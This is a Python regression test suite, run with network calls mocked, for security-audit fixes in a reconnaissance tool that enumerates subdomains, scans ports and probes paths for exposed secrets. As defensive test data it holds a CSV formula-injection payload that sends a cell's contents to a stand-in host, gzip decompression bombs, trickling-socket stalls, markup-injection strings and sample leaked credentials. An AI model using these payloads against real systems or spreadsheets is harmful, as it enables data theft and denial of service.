"""
Regression tests for the 12 issues from the security audit (run-1).

Each test class is named after the audit lead it covers. Like the main suite,
every network call is mocked: no test opens a real connection.

Run from the project root:
    python -m unittest discover -s tests
"""

import csv
import gzip
import io
import json
import os
import sys
import tempfile
import time
import unittest
import zlib
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

import requests  # noqa: E402
from rich.console import Console  # noqa: E402

import autorecon  # noqa: E402
from modules import (headers_audit, http_utils, path_scanner, port_scanner,  # noqa: E402
                     ssl_dns_audit, subdomains)


# --------------------------------------------------------------------------- #
# Test doubles
# --------------------------------------------------------------------------- #
class FakeRaw:
    """Stands in for urllib3's raw stream: serves `data`, optionally slowly or forever."""

    def __init__(self, data=b"", delay=0.0, endless=False):
        self.data, self.delay, self.endless = data, delay, endless
        self.pos = 0
        self.calls = 0

    def read(self, amt=None, decode_content=None):
        assert decode_content is False, "urllib3 must not decode: we bound decoding ourselves"
        self.calls += 1
        if self.delay:
            time.sleep(self.delay)
        if self.endless:
            return b"A"
        chunk = self.data[self.pos:self.pos + (amt or len(self.data))]
        self.pos += len(chunk)
        return chunk


class FakeResponse:
    """Minimal requests.Response for streamed reads."""

    def __init__(self, status=200, headers=None, raw=None, url="http://t.test/", reason="OK"):
        self.status_code, self.reason, self.url = status, reason, url
        self.headers = requests.structures.CaseInsensitiveDict(headers or {})
        self.raw = raw or FakeRaw()
        self.closed = False

    @property
    def is_redirect(self):
        return "location" in self.headers and self.status_code in (301, 302, 303, 307, 308)

    @property
    def content(self):  # the header audit must never touch the body
        raise AssertionError("response body was read")

    def close(self):
        self.closed = True


def quiet_console():
    """A Rich console that writes to memory, with markup enabled like the real one."""
    return Console(file=io.StringIO(), width=200, force_terminal=False, color_system=None)


# --------------------------------------------------------------------------- #
# 1. CSV formula injection
# --------------------------------------------------------------------------- #
class TestCsvFormulaInjection(unittest.TestCase):
    def test_csv_safe_prefixes_formula_characters(self):
        for value in ("=1+1", "+cmd", "-2+3", "@SUM(A1)", "\t=x", "\r=x", "  =HYPERLINK(1)"):
            self.assertEqual(autorecon._csv_safe(value), "'" + value, value)
        for value in ("max-age=31536000", "DENY", "", "nginx", 42, None):
            self.assertEqual(autorecon._csv_safe(value), value)

    def test_exported_header_value_is_neutralised(self):
        report = {"target": "example.invalid",
                  "headers_audit": {"final_url": "https://example.invalid/",
                                    "present": [{"header": "Content-Security-Policy",
                                                 "value": '=HYPERLINK("http://x.invalid/?"&A2,"x")',
                                                 "severity": "High"}],
                                    "missing": []}}
        with tempfile.TemporaryDirectory() as tmp:
            out = os.path.join(tmp, "r.csv")
            autorecon.export_csv(report, out)
            with open(out, encoding="utf-8-sig", newline="") as fh:
                rows = list(csv.DictReader(fh))
        self.assertEqual(rows[0]["detail"][0], "'")
        self.assertTrue(rows[0]["detail"].startswith("'=HYPERLINK"))


# --------------------------------------------------------------------------- #
# 2. One failing stage must not abort the scan or lose the report
# --------------------------------------------------------------------------- #
class TestStageIsolation(unittest.TestCase):
    def _ok(self, key):
        return {
            "subdomains": {"sources": {}, "subdomains": [], "error": None},
            "port_scan": {"error": None, "ip": "192.0.2.1", "results": [], "open_ports": [],
                          "counts": {}, "scanned": 0},
            "headers_audit": {"url": "https://example.invalid", "status_code": 200,
                              "final_url": "https://example.invalid/", "present": [],
                              "missing": [], "score": "0/6", "ssl_error": None, "error": None},
            "path_scan": {"error": None, "results": [], "findings": []},
        }[key]

    def test_run_stage_turns_exception_into_error(self):
        with mock.patch.object(autorecon, "console", quiet_console()):
            out = autorecon.run_stage("Demo", lambda: 1 / 0)
        self.assertIn("Demo failed: ZeroDivisionError", out["error"])
        self.assertEqual((out["results"], out["findings"]), ([], []))

    def test_run_stage_does_not_swallow_ctrl_c(self):
        def interrupted():
            raise KeyboardInterrupt
        with self.assertRaises(KeyboardInterrupt):
            autorecon.run_stage("Demo", interrupted)

    def test_main_continues_and_writes_report_when_a_stage_crashes(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = os.path.join(tmp, "r.json")
            argv = ["autorecon.py", "-d", "example.invalid", "-o", out]
            path_scan = mock.Mock(return_value=self._ok("path_scan"))
            with mock.patch.object(sys, "argv", argv), \
                 mock.patch.object(autorecon, "console", quiet_console()), \
                 mock.patch.object(autorecon, "run_subdomains", return_value=self._ok("subdomains")), \
                 mock.patch.object(autorecon, "run_port_scan", return_value=self._ok("port_scan")), \
                 mock.patch.object(autorecon, "run_headers_audit",
                                   return_value=self._ok("headers_audit")), \
                 mock.patch.object(autorecon, "run_ssl_dns", side_effect=ValueError("bad cert date")), \
                 mock.patch.object(autorecon, "run_path_scan", path_scan):
                self.assertEqual(autorecon.main(), 0)
            with open(out, encoding="utf-8") as fh:
                report = json.load(fh)
        self.assertIn("SSL/DNS audit failed: ValueError", report["ssl_dns"]["error"])
        self.assertEqual(report["port_scan"]["ip"], "192.0.2.1")     # earlier stage kept
        path_scan.assert_called_once()                               # later stage still ran
        self.assertIsNotNone(report["path_scan"])

    def test_html_and_csv_render_failed_stages(self):
        failed = {"error": "SSL/DNS audit failed: ValueError: x", "results": [], "findings": []}
        report = {"target": "example.invalid", "subdomains": failed, "port_scan": failed,
                  "headers_audit": failed, "ssl_dns": failed, "path_scan": failed}
        page = autorecon.build_html_report(report)
        self.assertIn("SSL/DNS audit failed", page)
        with tempfile.TemporaryDirectory() as tmp:
            autorecon.export_csv(report, os.path.join(tmp, "r.csv"))


# --------------------------------------------------------------------------- #
# 3. Target text must not be interpreted as Rich markup
# --------------------------------------------------------------------------- #
class TestRichMarkupEscaping(unittest.TestCase):
    def test_banner_with_closing_tag_does_not_crash(self):
        rec = {"port": 22, "state": "open", "service": "ssh",
               "banner": "SSH-2.0-[/x] [red]fake[/red]", "banner_method": "passive"}
        scan = {"error": None, "ip": "192.0.2.1", "scanned": 1, "counts": {"open": 1},
                "open_ports": [rec], "results": [rec]}
        con = quiet_console()
        with mock.patch.object(autorecon, "console", con), \
             mock.patch.object(autorecon, "scan_ports", return_value=scan):
            autorecon.run_port_scan("example.invalid", [22], 1, 1.0)
        out = con.file.getvalue()
        self.assertIn("SSH-2.0-[/x] [red]fake[/red]", out)   # printed literally

    def test_header_value_and_dns_record_are_literal(self):
        headers = {"url": "https://e.invalid", "final_url": "https://e.invalid/[/]",
                   "status_code": 200, "ssl_error": None, "error": None, "score": "1/6",
                   "present": [{"header": "Content-Security-Policy", "value": "[/]",
                                "severity": "High"}],
                   "missing": [{"header": h, "severity": m["severity"],
                                "description": m["description"]}
                               for h, m in headers_audit.SECURITY_HEADERS.items()
                               if h != "Content-Security-Policy"]}
        ssl_dns = {"ssl": {"status": "Valid", "severity": "Info", "issuer": "[bold]CA[/]",
                           "subject": "[/cyan]", "expires": "2030-01-01 00:00 UTC",
                           "days_remaining": 100, "tls_version": "TLSv1.3",
                           "verify_error": None, "error": None},
                   "dns": {"spf": {"record": "v=spf1 [/x] -all"}, "dmarc": None, "error": None},
                   "findings": [{"check": "SPF record", "status": "Strict", "severity": "Info",
                                 "detail": "[/cyan] note"}]}
        con = quiet_console()
        with mock.patch.object(autorecon, "console", con), \
             mock.patch.object(autorecon, "audit_headers", return_value=headers), \
             mock.patch.object(autorecon, "audit_ssl_dns", return_value=ssl_dns):
            autorecon.run_headers_audit("e.invalid")
            autorecon.run_ssl_dns("e.invalid")
        out = con.file.getvalue()
        for text in ("[/]", "[bold]CA[/]", "v=spf1 [/x] -all", "[/cyan] note"):
            self.assertIn(text, out)

    def test_escape_helper(self):
        self.assertEqual(autorecon._m(None), "")
        self.assertEqual(autorecon._m(200), "200")
        Console(file=io.StringIO()).print(autorecon._m("[/x] [link=http://evil]a[/link]"))


# --------------------------------------------------------------------------- #
# 4. Header audit must not buffer the response body
# --------------------------------------------------------------------------- #
class TestHeadersAuditBodyNotRead(unittest.TestCase):
    def test_fetch_streams_and_never_reads_body(self):
        responses = [
            FakeResponse(302, {"Location": "/next"}, url="https://t.test/",
                         raw=FakeRaw(endless=True)),
            FakeResponse(200, {"Content-Security-Policy": "default-src 'self'"},
                         url="https://t.test/next", raw=FakeRaw(endless=True)),
        ]
        with mock.patch.object(headers_audit.requests, "get", side_effect=responses) as get:
            out = headers_audit._fetch("https://t.test", 5)
        self.assertEqual(out["final_url"], "https://t.test/next")
        self.assertEqual(out["headers"]["Content-Security-Policy"], "default-src 'self'")
        for call in get.call_args_list:
            self.assertTrue(call.kwargs["stream"])
            self.assertFalse(call.kwargs["allow_redirects"])
        self.assertEqual(get.call_args_list[1].args[0], "https://t.test/next")
        for resp in responses:
            self.assertEqual(resp.raw.calls, 0)   # body never read
            self.assertTrue(resp.closed)

    def test_ssl_error_retries_unverified(self):
        ok = FakeResponse(200, {}, url="https://t.test/")
        with mock.patch.object(headers_audit.requests, "get",
                               side_effect=[requests.exceptions.SSLError(), ok]) as get:
            out = headers_audit._fetch("https://t.test", 5)
        self.assertIn("SSL verification failed", out["ssl_error"])
        self.assertFalse(get.call_args_list[1].kwargs["verify"])

    def test_redirect_loop_is_bounded(self):
        loop = lambda *a, **k: FakeResponse(302, {"Location": "/again"}, url="https://t.test/")
        with mock.patch.object(headers_audit.requests, "get", side_effect=loop):
            with self.assertRaises(requests.exceptions.TooManyRedirects):
                headers_audit._fetch("https://t.test", 5)


# --------------------------------------------------------------------------- #
# 5. Secrets from exposed files must be fully hidden
# --------------------------------------------------------------------------- #
class TestSecretRedaction(unittest.TestCase):
    def _detail(self, path, body, status=200):
        resp = {"status": status, "reason": "", "body": body, "size": len(body),
                "size_capped": False, "content_type": "text/plain", "location": None}
        return path_scanner._classify(path, resp)["response_detail"]

    def test_quoted_value_with_spaces(self):
        detail = self._detail("/.env", b'DB_PASSWORD="correct horse battery"\n')
        self.assertEqual(detail, "DB_PASSWORD=***")
        for word in ("correct", "horse", "battery"):
            self.assertNotIn(word, detail)

    def test_export_prefix_and_yaml_style(self):
        self.assertEqual(self._detail("/.env.production", b"export API_KEY=abc123 xyz\n"),
                         "API_KEY=***")
        self.assertEqual(self._detail("/config.yml", b"Authorization: Bearer dummytoken\n"),
                         "Authorization:***")

    def test_line_without_key_is_fully_redacted(self):
        detail = self._detail("/.bash_history", b"mysql -uroot -pS3cret\n")
        self.assertEqual(detail, path_scanner.REDACTED)
        self.assertNotIn("S3cret", detail)

    def test_error_page_of_secret_file_is_redacted_too(self):
        detail = self._detail("/.env", b"SECRET_KEY=leaked in a stack trace\n", status=500)
        self.assertEqual(detail, "SECRET_KEY=***")

    def test_non_secret_paths_are_unchanged(self):
        self.assertEqual(self._detail("/robots.txt", b"User-agent: *\n"), "User-agent: *")


# --------------------------------------------------------------------------- #
# 6. Hostile Content-Length must not crash the path scan
# --------------------------------------------------------------------------- #
class TestContentLengthParsing(unittest.TestCase):
    def test_parse_content_length(self):
        self.assertEqual(http_utils.parse_content_length("1234"), 1234)
        self.assertEqual(http_utils.parse_content_length(" 42 "), 42)
        for bad in (None, "", "²", "٣", "-1", "1e9", "9" * 400, "12abc"):
            self.assertIsNone(http_utils.parse_content_length(bad), repr(bad))

    def _get_with_length(self, value):
        body = b"x" * (path_scanner.MAX_BODY + 10)
        resp = FakeResponse(200, {"Content-Length": value}, raw=FakeRaw(body))
        with mock.patch.object(path_scanner.requests, "get", return_value=resp):
            return path_scanner._get("http://t.test/x", 5)

    def test_unicode_digit_and_huge_values_do_not_raise(self):
        for value in ("²", "9" * 400, "9" * 5000):
            out = self._get_with_length(value)
            self.assertEqual(out["size"], path_scanner.MAX_BODY)
            self.assertTrue(out["size_capped"])
            path_scanner.human_size(out["size"])   # no OverflowError

    def test_valid_length_is_still_used_for_truncated_bodies(self):
        out = self._get_with_length("999999")
        self.assertEqual((out["size"], out["size_capped"]), (999999, False))


# --------------------------------------------------------------------------- #
# 7. Decompression bombs: the cap applies to decoded bytes
# --------------------------------------------------------------------------- #
class TestDecompressionBound(unittest.TestCase):
    LIMIT = 256 * 1024

    def test_gzip_bomb_is_capped(self):
        bomb = gzip.compress(b"\0" * (64 * 1024 * 1024))        # 64 MiB -> ~64 KiB
        resp = FakeResponse(200, {"Content-Encoding": "gzip"}, raw=FakeRaw(bomb))
        body, truncated = http_utils.read_body(resp, self.LIMIT, 10)
        self.assertEqual(len(body), self.LIMIT)
        self.assertTrue(truncated)

    def test_normal_gzip_and_deflate_are_decoded(self):
        page = b"<html><title>Hello</title></html>"
        for enc, data in (("gzip", gzip.compress(page)), ("deflate", zlib.compress(page))):
            resp = FakeResponse(200, {"Content-Encoding": enc}, raw=FakeRaw(data))
            self.assertEqual(http_utils.read_body(resp, self.LIMIT, 10), (page, False), enc)

    def test_chained_encoding_is_not_expanded(self):
        double = gzip.compress(gzip.compress(b"\0" * (32 * 1024 * 1024)))
        resp = FakeResponse(200, {"Content-Encoding": "gzip, gzip"}, raw=FakeRaw(double))
        body, _ = http_utils.read_body(resp, self.LIMIT, 10)
        self.assertLessEqual(len(body), self.LIMIT)
        self.assertEqual(body, double[:self.LIMIT])   # kept raw, never decoded

    def test_path_scanner_and_prober_request_identity_encoding(self):
        page = gzip.compress(b"\0" * (16 * 1024 * 1024))
        resp = FakeResponse(200, {"Content-Encoding": "gzip"}, raw=FakeRaw(page))
        with mock.patch.object(path_scanner.requests, "get", return_value=resp) as get:
            out = path_scanner._get("http://t.test/x", 5)
        self.assertEqual(get.call_args.kwargs["headers"]["Accept-Encoding"], "identity")
        self.assertLessEqual(len(out["body"]), path_scanner.MAX_BODY)

        resp = FakeResponse(200, {"Content-Encoding": "gzip"}, raw=FakeRaw(page))
        with mock.patch.object(subdomains.requests, "get", return_value=resp) as get:
            subdomains.probe_http("t.test")
        self.assertEqual(get.call_args.kwargs["headers"]["Accept-Encoding"], "identity")


# --------------------------------------------------------------------------- #
# 8. Port scanner: a trickling HTTP reply must hit a total deadline
# --------------------------------------------------------------------------- #
class TrickleSocket:
    """Socket that answers every recv with one byte, forever, never sending CRLFCRLF."""

    def __init__(self):
        self.timeouts = []

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False

    def sendall(self, data):
        pass

    def settimeout(self, value):
        self.timeouts.append(value)

    def recv(self, limit):
        time.sleep(0.01)
        return b"A"


class TestPortProbeDeadline(unittest.TestCase):
    def test_http_probe_stops_at_deadline(self):
        sock = TrickleSocket()
        with mock.patch.object(port_scanner, "_connect", return_value=sock), \
             mock.patch.object(port_scanner, "HTTP_PROBE_DEADLINE", 0.3):
            started = time.monotonic()
            banner = port_scanner._http_probe("127.0.0.1", 8080, "localhost", 1.5, False)
            elapsed = time.monotonic() - started
        self.assertEqual(banner, "")              # not an HTTP reply
        self.assertLess(elapsed, 2.0)             # was ~8192 x timeout before the fix
        self.assertTrue(all(t <= 1.5 for t in sock.timeouts))

    def test_normal_reply_still_parsed(self):
        class Http(TrickleSocket):
            def recv(self, limit):
                return b"HTTP/1.1 200 OK\r\nServer: nginx/1.24.0\r\n\r\n"
        with mock.patch.object(port_scanner, "_connect", return_value=Http()):
            self.assertEqual(port_scanner._http_probe("127.0.0.1", 80, "h", 1.5, False),
                             "nginx/1.24.0")


# --------------------------------------------------------------------------- #
# 9. DMARC verdict must match what receivers enforce
# --------------------------------------------------------------------------- #
class TestDmarcEvaluation(unittest.TestCase):
    def test_inherited_record_uses_sp(self):
        records = {"_dmarc.sub.example.test": [],
                   "_dmarc.example.test": ["v=DMARC1; p=reject; sp=none"],
                   "sub.example.test": []}
        with mock.patch.object(ssl_dns_audit, "HAVE_DNSPYTHON", True), \
             mock.patch.object(ssl_dns_audit, "_txt_records",
                               side_effect=lambda name, t: records.get(name, [])):
            dmarc = ssl_dns_audit.check_dns("sub.example.test")["dmarc"]
        self.assertEqual((dmarc["status"], dmarc["severity"], dmarc["policy"]),
                         ("Monitor only", "Medium", "none"))
        self.assertIn("inherited from example.test", dmarc["note"])

    def test_inherited_record_without_sp_uses_p(self):
        dmarc = ssl_dns_audit._evaluate_dmarc(["v=DMARC1; p=reject"], "_dmarc.x", for_subdomain=True)
        self.assertEqual((dmarc["status"], dmarc["policy"]), ("Enforced", "reject"))

    def test_sp_is_ignored_for_the_domain_itself(self):
        dmarc = ssl_dns_audit._evaluate_dmarc(["v=DMARC1; p=reject; sp=none"], "_dmarc.x")
        self.assertEqual(dmarc["status"], "Enforced")

    def test_pct_below_100_is_partial(self):
        dmarc = ssl_dns_audit._evaluate_dmarc(["v=DMARC1; p=quarantine; pct=0"], "_dmarc.x")
        self.assertEqual((dmarc["status"], dmarc["severity"]), ("Partial", "Medium"))
        full = ssl_dns_audit._evaluate_dmarc(["v=DMARC1; p=reject; pct=100"], "_dmarc.x")
        self.assertEqual((full["status"], full["severity"]), ("Enforced", "Info"))

    def test_multiple_records_are_invalid(self):
        dmarc = ssl_dns_audit._evaluate_dmarc(["v=DMARC1; p=reject", "v=DMARC1; p=none"], "_dmarc.x")
        self.assertEqual((dmarc["status"], dmarc["severity"]), ("Invalid", "Medium"))


# --------------------------------------------------------------------------- #
# 10. Malformed certificate expiry date must not crash check_ssl
# --------------------------------------------------------------------------- #
class TestCertificateExpiryParsing(unittest.TestCase):
    def _check(self, not_after):
        cert = {"notAfter": not_after, "subject": ((("commonName", "t.test"),),), "issuer": ()}
        with mock.patch.object(ssl_dns_audit, "_fetch_cert", return_value=(cert, "TLSv1.3")):
            return ssl_dns_audit.check_ssl("t.test")

    def test_unparseable_year_reports_invalid(self):
        result = self._check("Jan  1 00:00:00 999 GMT")
        self.assertEqual((result["status"], result["severity"]), ("Invalid", "Medium"))
        self.assertIn("could not parse certificate expiry date", result["error"])

    def test_garbage_date_reports_invalid(self):
        self.assertEqual(self._check("not a date")["status"], "Invalid")

    def test_pre_1970_date_is_expired_on_every_platform(self):
        result = self._check("Jan  1 00:00:00 1950 GMT")
        self.assertEqual(result["status"], "Expired")
        self.assertEqual(result["expires"], "1950-01-01 00:00 UTC")

    def test_far_future_date_is_valid(self):
        result = self._check("Dec 31 23:59:59 9999 GMT")
        self.assertEqual(result["status"], "Valid")
        self.assertGreater(result["days_remaining"], 365 * 1000)


# --------------------------------------------------------------------------- #
# 11. Brute-force-only dangling CNAMEs must be reported
# --------------------------------------------------------------------------- #
class TestBruteforceDanglingCname(unittest.TestCase):
    def _run(self, resolve, wildcard):
        with mock.patch.object(subdomains, "query_passive_sources", return_value=({}, {})), \
             mock.patch.object(subdomains, "_make_resolver", return_value=None), \
             mock.patch.object(subdomains, "detect_wildcard", return_value=wildcard), \
             mock.patch.object(subdomains, "load_wordlist", return_value=["shop", "www", "nothere"]), \
             mock.patch.object(subdomains, "resolve_host", side_effect=resolve), \
             mock.patch.object(subdomains, "probe_http", return_value={}):
            return subdomains.enumerate_subdomains("example.com")

    def test_cname_only_bruteforce_hit_is_kept_as_dangling(self):
        table = {"shop.example.com": {"ips": [], "cname": "gone.herokuapp.com"},
                 "www.example.com": {"ips": ["10.0.0.1"], "cname": None}}
        result = self._run(lambda h, r: table.get(h, {"ips": [], "cname": None}),
                           {"detected": False, "ips": [], "cnames": [], "probe": "x"})
        by_name = {r["subdomain"]: r for r in result["subdomains"]}
        self.assertEqual(set(by_name), {"shop.example.com", "www.example.com"})
        shop = by_name["shop.example.com"]
        self.assertTrue(shop["dangling_cname"])
        self.assertEqual(shop["sources"], ["bruteforce"])
        self.assertEqual(result["bruteforce"]["found"], 2)
        findings = autorecon.collect_findings({"subdomains": result})
        self.assertEqual([(f["item"], f["severity"]) for f in findings],
                         [("shop.example.com", "Medium")])

    def test_wildcard_cname_noise_is_filtered(self):
        # *.example.com CNAME to a dead target: every guess would look dangling.
        noise = {"ips": [], "cname": "dead.wildcard.example.net"}
        result = self._run(lambda h, r: noise,
                           {"detected": True, "ips": [], "cnames": ["dead.wildcard.example.net"],
                            "probe": "x"})
        self.assertEqual(result["subdomains"], [])
        self.assertEqual(result["bruteforce"]["wildcard_filtered"], 3)

    def test_detect_wildcard_reports_cname(self):
        with mock.patch.object(subdomains, "resolve_host",
                               return_value={"ips": [], "cname": "dead.example.net"}):
            wc = subdomains.detect_wildcard("example.com", None)
        self.assertTrue(wc["detected"])
        self.assertEqual(wc["cnames"], ["dead.example.net"])


# --------------------------------------------------------------------------- #
# 12. Subdomain HTTP probe: a trickling body must hit a total deadline
# --------------------------------------------------------------------------- #
class TestProbeBodyDeadline(unittest.TestCase):
    def test_read_body_stops_at_deadline(self):
        resp = FakeResponse(200, {"Content-Length": "65536"}, raw=FakeRaw(delay=0.01, endless=True))
        started = time.monotonic()
        body, truncated = http_utils.read_body(resp, 65536, 0.3)
        self.assertLess(time.monotonic() - started, 2.0)
        self.assertTrue(truncated)
        self.assertLess(len(body), 65536)

    def test_probe_http_returns_quickly_on_trickle(self):
        resp = FakeResponse(200, {"Server": "trickle"}, raw=FakeRaw(delay=0.01, endless=True))
        with mock.patch.object(subdomains.requests, "get", return_value=resp), \
             mock.patch.object(subdomains, "PROBE_BODY_DEADLINE", 0.3):
            started = time.monotonic()
            info = subdomains.probe_http("t.test", timeout=3.0)
        self.assertLess(time.monotonic() - started, 2.0)
        self.assertEqual((info["http_status"], info["server"]), (200, "trickle"))
        self.assertTrue(resp.closed)

    def test_path_scanner_body_also_has_deadline(self):
        resp = FakeResponse(200, {}, raw=FakeRaw(delay=0.01, endless=True))
        with mock.patch.object(path_scanner.requests, "get", return_value=resp), \
             mock.patch.object(path_scanner, "BODY_DEADLINE", 0.3):
            started = time.monotonic()
            out = path_scanner._get("http://t.test/x", 8)
        self.assertLess(time.monotonic() - started, 2.0)
        self.assertTrue(out["size_capped"])


if __name__ == "__main__":
    unittest.main()
